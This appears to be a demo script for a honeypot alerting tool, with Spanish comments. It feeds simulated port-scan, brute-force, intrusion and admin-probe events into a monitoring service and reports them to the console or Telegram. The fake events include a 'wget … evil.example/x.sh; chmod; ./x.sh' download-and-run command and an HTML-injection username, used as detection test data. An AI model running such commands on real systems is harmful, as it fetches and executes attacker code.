"""Demo sin honeypots: simula ataques y muestra los mensajes.

    python demo_attacks.py            # imprime en consola
    # con TELEGRAM_BOT_TOKEN y TELEGRAM_CHAT_ID en .env, los manda a tu grupo

Los ataques se cierran a los DEMO_IDLE segundos (por defecto 20) en vez de 30 min.
No levantes la API al mismo tiempo con el mismo token: solo un proceso puede
escuchar comandos del bot.
"""
import asyncio
import os

from app.alerts.console import ConsoleNotifier
from app.alerts.formatting import format_attack_report
from app.attacks.repository import SqliteRepository
from app.attacks.service import AttackService
from app.events.schemas import EventIn
from app.events.service import IngestService
from app.reports.service import ReportService
from app.shared.config import load_settings

IDLE = int(os.getenv("DEMO_IDLE", "20"))


def build_notifier():
    s = load_settings()
    if s.telegram_token and s.telegram_chat_id:
        from app.alerts.telegram import TelegramNotifier

        print("Enviando a Telegram...")
        return TelegramNotifier(s.telegram_token, s.telegram_chat_id,
                                min_interval=s.telegram_min_interval,
                                edit_interval=5, topics=s.telegram_topics)
    print("Sin Telegram configurado: se imprime en consola.")
    return ConsoleNotifier()


async def main() -> None:
    repo = SqliteRepository(":memory:")
    notifier = build_notifier()
    ingest = IngestService(repo, notifier, idle_seconds=IDLE)
    attacks = AttackService(repo)
    reports = ReportService(repo, attacks)
    background = asyncio.create_task(notifier.run_background())

    async def send(sensor: str, **event) -> dict:
        return await ingest.ingest(sensor, EventIn(**event))

    # 1) Escaneo tipo nmap contra el nivel 2 (varios puertos seguidos = UN ataque)
    for port in (21, 22, 23, 80, 443, 445, 3306):
        await send("nivel2-medio", type="connection", src_ip="203.0.113.45",
                   dst_port=port, country="NL")
        await ingest.drain()

    # 2) Fuerza bruta + intrusion + malware desde otra IP contra el nivel 1
    ip = "192.0.2.99"
    for i in range(40):
        await send("nivel1-abierto", type="login_failed", src_ip=ip, country="CN",
                   username=("root", "admin", "ubuntu", "pi")[i % 4], password=f"pass{i % 7}")
    await ingest.drain()
    await send("nivel1-abierto", type="login_success", src_ip=ip, country="CN",
               username="root", password="123456")
    await send("nivel1-abierto", type="command", src_ip=ip, country="CN", command="uname -a")
    await ingest.drain()
    first = await send("nivel1-abierto", type="command", src_ip=ip, country="CN",
                       command="wget http://evil.example/x.sh; chmod +x x.sh; ./x.sh")
    await ingest.drain()
    await send("nivel1-abierto", type="file_download", src_ip=ip, country="CN",
               url="http://evil.example/x.sh", sha256="a" * 64)
    await ingest.drain()

    # 3) Alguien intenta entrar al SSH real del nivel 3 (con HTML hostil de regalo)
    await send("nivel3-max", type="admin_probe", src_ip="198.51.100.7", dst_port=49222,
               username="<b>root</b>", country="US")
    await ingest.drain()

    print(f"\n... esperando {IDLE + 2} s para que los ataques se den por finalizados ...")
    await asyncio.sleep(IDLE + 2)
    closed = await ingest.sweep()
    await ingest.drain()
    print(f"\nAtaques cerrados: {closed}")

    from re import sub
    print("\n=== Reporte del ataque de intrusion (texto de /reporte) ===")
    print(sub(r"<[^>]+>", "", format_attack_report(reports.attack_report(first["attack_id"]))))

    background.cancel()
    await notifier.close()


if __name__ == "__main__":
    asyncio.run(main())
